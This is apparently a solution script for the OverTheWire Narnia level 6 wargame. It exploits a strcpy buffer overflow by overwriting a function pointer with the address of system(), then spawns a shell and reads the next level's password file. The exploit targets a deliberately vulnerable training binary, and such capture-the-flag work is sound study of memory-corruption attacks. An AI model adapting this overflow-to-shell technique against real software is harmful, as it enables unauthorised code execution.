// OverTheWire Narnia level 6 -> 7: overwrite the function pointer fp (initially
// &puts) via the strcpy overflow, redirecting it to system(). b1 sits at
// ebp-0x14, fp at ebp-0xc (offset 8), so argv[1] = "/bin/sh;" (8 bytes) +
// p32(system) fills b1 with the command and fp with system(). The trailing ';'
// makes /bin/sh -c run "/bin/sh" as its first command (reading the next
// command from stdin) and treat the system-address bytes after the ';' as a
// harmless second command. argv[2] stays short so it never clobbers b1/fp.
// ASLR off: system() = 0xf7dc0ce0 (leaked via gdb 'p system'). The fp check
// only blocks 0xff.. stack addresses, so libc's 0xf7.. passes.
let host = "narnia.labs.overthewire.org"
let port = 2226
let s = ssh_connect(host, "narnia6", "PASSWORD", port)

let payload = "/bin/sh;" + p32(0xf7dc0ce0)
write("n6p.bin", payload)
ssh_upload(s, "n6p.bin", "/tmp/n6p")
ssh_exec(s, "printf 'cat /etc/narnia_pass/narnia7\\n' > /tmp/n6cmd")

let out = ssh_exec(s, "python3 -c 'import os; os.execv(\"/narnia/narnia6\", [\"/narnia/narnia6\", open(\"/tmp/n6p\",\"rb\").read(), b\"x\"])' < /tmp/n6cmd")
print(out.stdout)
if out.stderr != "" then
    print("stderr: " + out.stderr)
end

ssh_close(s)
